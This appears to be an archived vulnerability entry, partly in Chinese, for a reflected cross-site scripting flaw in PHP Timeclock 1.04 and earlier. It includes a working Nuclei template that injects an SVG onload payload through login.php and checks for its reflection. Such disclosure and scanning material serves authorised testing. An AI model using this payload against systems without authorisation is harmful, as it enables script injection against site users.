---
title: 'php-timeclock-xss: PHP Timeclock <=1.04 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PHP Timeclock
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/php-timeclock-xss.yaml
biupoc_url: https://poc.biu.life/ti/eyA-jAqlUzv6A1_mLwg3yvBwAggOaSuM5YTYAT12CZ9mBI0lDns9fXBLRm4CSvx1Z37baDHxFwz0CPZiyL9XKxvky8HRaASx255bVmHjuqw
references:
- https://www.exploit-db.com/exploits/49853
- https://docs.escape.tech/documentation/reference/vulnerabilities/php_timeclock_xss/
- https://github.com/tcbutler320/PHP-Timeclock-1.04-XSS-SQLI
- https://gist.github.com/tcbutler320/7d376ff6298f60ba9c69886d94a839de
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/php-timeclock-xss.yaml
- https://s4e.io/tools/php-timeclock-cross-site-scripting
- https://www.reddit.com/r/cybersecurity/comments/nc8fiq/php_timeclock_104_sqlixss_disclosure_a_deep_dive/
---

# php-timeclock-xss: PHP Timeclock <=1.04 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eyA-jAqlUzv6A1_mLwg3yvBwAggOaSuM5YTYAT12CZ9mBI0lDns9fXBLRm4CSvx1Z37baDHxFwz0CPZiyL9XKxvky8HRaASx255bVmHjuqw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PHP Timeclock
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHP Timeclock 1.04 and prior contains multiple cross-site scripting vulnerabilities via login.php, timeclock.php, reports/audit.php. and reports/timerpt.php

## PoC

```yaml
id: php-timeclock-xss

info:
  name: PHP Timeclock <=1.04 - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: PHP Timeclock 1.04 and prior contains multiple cross-site scripting vulnerabilities via login.php, timeclock.php, reports/audit.php. and reports/timerpt.php
  reference:
    - https://www.exploit-db.com/exploits/49853
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: xss,php,timeclock,edb,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/login.php/'%3E%3Csvg/onload=alert%60{{randstr}}%60%3E"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<svg/onload=alert`{{randstr}}`>"
          - "PHP Timeclock Admin Login"
        part: body
        condition: and

      - type: word
        words:
          - "text/html"
        part: header
# digest: 4a0a00473045022100cfb64c2a98c2aa8e3b3d30a35a9dd3e5224f757bf989c7fa43e8f7b3ad3a317c02206881c753c42664dd4242418aab6dcdc1b4b09bc25941d8742503864eabcccc08:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_php-timeclock-xss-php-timeclock-1-04-cross-site-scripting.yaml`](../../pocs/2025/2025_php-timeclock-xss-php-timeclock-1-04-cross-site-scripting.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/49853
- https://docs.escape.tech/documentation/reference/vulnerabilities/php_timeclock_xss/
- https://github.com/tcbutler320/PHP-Timeclock-1.04-XSS-SQLI
- https://gist.github.com/tcbutler320/7d376ff6298f60ba9c69886d94a839de
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/php-timeclock-xss.yaml
- https://s4e.io/tools/php-timeclock-cross-site-scripting
- https://www.reddit.com/r/cybersecurity/comments/nc8fiq/php_timeclock_104_sqlixss_disclosure_a_deep_dive/
